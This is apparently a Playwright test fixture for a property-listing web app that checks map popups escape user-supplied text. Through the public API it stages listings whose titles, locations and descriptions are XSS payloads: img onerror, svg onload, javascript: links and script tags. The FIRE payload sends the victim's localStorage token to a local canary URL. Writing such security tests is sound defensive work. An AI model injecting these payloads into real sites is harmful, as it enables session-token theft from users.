// The listings the map-popup and image-privacy specs look at, staged once per run.
//
// Staged the way an attacker would stage them: an ordinary sign-up that an admin approved as
// an agent creates listings through the public API whose title, location and description are
// script payloads. Every spec that needs listings uses THESE (and adds none of its own): the
// map-popup spec counts the pins on the map, so the set must be the same whichever spec runs
// first. The result is cached in the run's temp directory and dies with it.
const fs = require('fs');
const path = require('path');
const { expect } = require('@playwright/test');
const h = require('./helpers.cjs');

const CANARY = 'http://127.0.0.1:9/xss-canary';
const FIRE = `window.__xss=(window.__xss||0)+1;fetch('${CANARY}?t='+localStorage.getItem('weespas_token'))`;

// One listing per payload. Titles and locations are capped at 255 characters by the API.
const HOSTILE_LISTINGS = [
  {
    key: 'img-onerror',
    title: `<img src=x onerror="${FIRE}">`,
    location_name: 'Kilimani',
  },
  {
    key: 'svg-attr-breakout',
    title: `"><svg onload="${FIRE}"></svg>`,
    location_name: 'Westlands',
  },
  {
    key: 'javascript-link',
    title: `<a href="javascript:${FIRE}">FREE viewing — tap here</a>`,
    location_name: 'Lavington',
  },
  {
    key: 'script-and-handler',
    title: '</h4></div><script>window.__xss=1</script><b onmouseover="window.__xss=1">Nice flat</b>',
    location_name: 'Karen',
  },
  {
    // The details panel opens this popup by itself: no click needed from the victim.
    key: 'address',
    title: 'Sunny two-bedroom near the mall',
    location_name: `<img src=x onerror="${FIRE}">`,
    description: `<img src=x onerror="${FIRE}"> <a href="javascript:${FIRE}">details</a> <script>${FIRE}</script>`,
  },
];

// Staged once per run and shared by every spec and both viewport projects.
// The file lives in the run's own temp directory, next to the SMS outbox, and dies with it.
const FIXTURE_FILE = path.join(path.dirname(process.env.E2E_OUTBOX), 'map-popup-xss-fixture.json');

/** `{ victim: {email, password}, listings: key -> {id, title, location_name, description} }`. */
async function stageHostileListings() {
  if (fs.existsSync(FIXTURE_FILE)) {
    return JSON.parse(fs.readFileSync(FIXTURE_FILE, 'utf8'));
  }

  // An empty database has no property categories and no API creates them.
  const seeded = h.runPython(['-m', 'PE.weespas.e2e.seed_listing_e2e', 'category', 'apartment']);
  expect(seeded.status, seeded.stderr).toBe(0);

  // The attacker: an ordinary sign-up that an admin approved as an agent — the real path.
  const attacker = await h.signUpViaApi(h.newPerson('agent'));
  const admin = await h.adminApi();
  const grant = await admin.patch(`admin/users/${attacker.id}/roles`, { data: { roles: ['user', 'agent'] } });
  expect(grant.status(), await grant.text()).toBe(200);
  await admin.dispose();

  const api = await h.apiContext(attacker.token);
  const listings = {};
  for (const [i, spec] of HOSTILE_LISTINGS.entries()) {
    const created = await api.post('properties', {
      data: {
        title: spec.title,
        description: spec.description || 'A perfectly ordinary description.',
        price: 45000 + i,
        currency: 'KES',
        listing_type: 'rent',
        category: 'apartment',
        location_name: spec.location_name,
        // Spread out (≈6 km apart) so each pin is separately visible after the ~1 km blur.
        latitude: -1.2921 + i * 0.055,
        longitude: 36.8219 + i * 0.055,
      },
    });
    expect(created.status(), await created.text()).toBe(201);
    const body = await created.json();
    // The API stores and returns the text exactly as typed: encoding is the frontend's job.
    expect(body.title).toBe(spec.title);
    expect(body.address.location_name).toBe(spec.location_name);
    listings[spec.key] = { id: body.id, ...spec };
  }
  await api.dispose();

  const person = await h.signUpViaApi(h.newPerson('victim'));
  const victim = { email: person.email, password: person.password };
  fs.writeFileSync(FIXTURE_FILE, JSON.stringify({ victim, listings }), { mode: 0o600 });
  return { victim, listings };
}

module.exports = { CANARY, FIRE, HOSTILE_LISTINGS, stageHostileListings };
